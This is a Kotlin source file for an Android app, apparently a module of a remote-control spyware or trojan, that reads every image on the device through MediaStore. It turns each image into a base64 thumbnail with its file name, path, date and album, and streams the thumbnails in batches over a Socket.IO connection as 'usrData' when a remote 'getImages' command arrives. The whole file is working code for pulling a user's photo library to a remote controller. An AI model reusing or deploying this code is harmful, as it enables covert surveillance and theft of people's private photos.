package mr.suraj.tasks

import android.content.Context
import android.provider.MediaStore
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.util.Base64
import android.util.Log
import io.socket.client.Socket
import java.io.ByteArrayOutputStream
import org.json.JSONObject
import org.json.JSONArray
import android.media.ThumbnailUtils
import mr.suraj.models.Image
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import kotlinx.coroutines.delay
import android.os.Build
import java.io.File

class PhotosTask(private val ctx: Context, private val socket: Socket) : BaseTask(ctx) {

    companion object {
        var isRunning = false
        const val BATCH_SIZE = 10  // Send 10 images at a time
        const val THUMBNAIL_SIZE = 150
    }

    private fun getImagesList(): ArrayList<Image> {
        val photoList = ArrayList<Image>()

        try {
            val projection = arrayOf(
                MediaStore.Images.Media._ID,
                MediaStore.Images.Media.DISPLAY_NAME,
                MediaStore.Images.Media.DATA,
                MediaStore.Images.Media.DATE_MODIFIED,
                MediaStore.Images.Media.BUCKET_DISPLAY_NAME
            )

            val selection = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                "${MediaStore.Images.Media.SIZE} > ?"
            } else {
                null
            }

            val selectionArgs = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                arrayOf("1024")  // Only images > 1KB
            } else {
                null
            }

            val sortOrder = "${MediaStore.Images.Media.DATE_MODIFIED} DESC"

            val cursor = ctx.contentResolver.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                projection,
                selection,
                selectionArgs,
                sortOrder
            ) ?: return photoList

            cursor.use {
                val dataColumn = it.getColumnIndexOrThrow(MediaStore.Images.Media.DATA)
                val nameColumn = it.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME)
                val dateColumn = it.getColumnIndexOrThrow(MediaStore.Images.Media.DATE_MODIFIED)
                val bucketColumn = it.getColumnIndexOrThrow(MediaStore.Images.Media.BUCKET_DISPLAY_NAME)

                while (it.moveToNext()) {
                    val path = it.getString(dataColumn)
                    val name = it.getString(nameColumn)
                    val date = it.getString(dateColumn)
                    val bucket = it.getString(bucketColumn) ?: "Unknown"

                    // Verify file exists
                    if (File(path).exists()) {
                        photoList.add(Image(name, path, date, bucket))
                    }
                }
            }
        } catch (e: Exception) {
            Log.e("PhotosTask", "Error querying images: ${e.message}")
        }

        return photoList
    }

    private fun getCompressedThumbnail(path: String): Bitmap? {
        return try {
            val options = BitmapFactory.Options().apply {
                inJustDecodeBounds = true
            }
            BitmapFactory.decodeFile(path, options)

            val sampleSize = calculateSampleSize(options.outWidth, options.outHeight, THUMBNAIL_SIZE)

            options.inJustDecodeBounds = false
            options.inSampleSize = sampleSize
            options.inPreferredConfig = Bitmap.Config.RGB_565

            val bitmap = BitmapFactory.decodeFile(path, options) ?: return null

            // Create thumbnail
            ThumbnailUtils.extractThumbnail(bitmap, THUMBNAIL_SIZE, THUMBNAIL_SIZE)
        } catch (e: Exception) {
            Log.e("PhotosTask", "Error creating thumbnail for $path: ${e.message}")
            null
        }
    }

    private fun calculateSampleSize(width: Int, height: Int, reqSize: Int): Int {
        var inSampleSize = 1
        if (height > reqSize || width > reqSize) {
            val halfHeight = height / 2
            val halfWidth = width / 2
            while ((halfHeight / inSampleSize) >= reqSize && (halfWidth / inSampleSize) >= reqSize) {
                inSampleSize *= 2
            }
        }
        return inSampleSize
    }

    private fun encodeImage(bm: Bitmap): String {
        val baos = ByteArrayOutputStream()
        bm.compress(Bitmap.CompressFormat.JPEG, 60, baos)  // Lower quality for thumbnails
        val b = baos.toByteArray()
        return Base64.encodeToString(b, Base64.NO_WRAP)
    }

    private fun uploadBatch(batch: List<Image>, batchIndex: Int, totalBatches: Int) {
        val imagesArray = JSONArray()

        batch.forEach { img ->
            try {
                val thumbnail = getCompressedThumbnail(img.path)
                if (thumbnail != null) {
                    val imageObj = JSONObject().apply {
                        put("name", img.name)
                        put("date", img.date)
                        put("bucket", img.bucket_name)
                        put("path", img.path)
                        put("image64", encodeImage(thumbnail))
                    }
                    imagesArray.put(imageObj)
                    thumbnail.recycle()
                }
            } catch (e: Exception) {
                Log.e("PhotosTask", "Error processing ${img.name}: ${e.message}")
            }
        }

        if (imagesArray.length() > 0) {
            val data = JSONObject().apply {
                put("photos", imagesArray.toString())
                put("dataType", "photosList")
                put("batchIndex", batchIndex)
                put("totalBatches", totalBatches)
                put("batchSize", imagesArray.length())
            }

            socket.emit("usrData", data)
            Log.d("PhotosTask", "Sent batch $batchIndex/$totalBatches (${imagesArray.length()} images)")
        }
    }

    suspend fun execute() = withContext(Dispatchers.IO) {
        if (isRunning) {
            Log.w("PhotosTask", "Already running, skipping...")
            return@withContext
        }

        isRunning = true

        try {
            val list = getImagesList()
            Log.d("PhotosTask", "Found ${list.size} images")

            if (list.isEmpty()) {
                sendEmptyResponse()
                return@withContext
            }

            val batches = list.chunked(BATCH_SIZE)
            val totalBatches = batches.size

            Log.d("PhotosTask", "Sending $totalBatches batches")

            batches.forEachIndexed { index, batch ->
                if (!isRunning) {
                    Log.d("PhotosTask", "Stopped by user")
                    return@withContext
                }

                uploadBatch(batch, index + 1, totalBatches)

                // Small delay between batches to prevent overwhelming the connection
                if (index < batches.size - 1) {
                    delay(500)
                }
            }

            Log.d("PhotosTask", "Completed sending all ${list.size} images")
            sendCompletionMessage(list.size)

        } catch (e: Exception) {
            Log.e("PhotosTask", "Error in execute: ${e.message}")
            sendError(e.message ?: "Unknown error")
        } finally {
            isRunning = false
        }
    }

    private fun sendEmptyResponse() {
        val data = JSONObject().apply {
            put("photos", "[]")
            put("dataType", "photosList")
            put("message", "No images found")
        }
        socket.emit("usrData", data)
    }

    private fun sendCompletionMessage(totalImages: Int) {
        val data = JSONObject().apply {
            put("dataType", "photosComplete")
            put("totalImages", totalImages)
            put("message", "Successfully sent $totalImages images")
        }
        socket.emit("usrData", data)
    }

    private fun sendError(message: String) {
        val data = JSONObject().apply {
            put("dataType", "error")
            put("command", "getImages")
            put("error", message)
        }
        socket.emit("usrData", data)
    }

    fun stop() {
        isRunning = false
        Log.d("PhotosTask", "Stop requested")
    }
}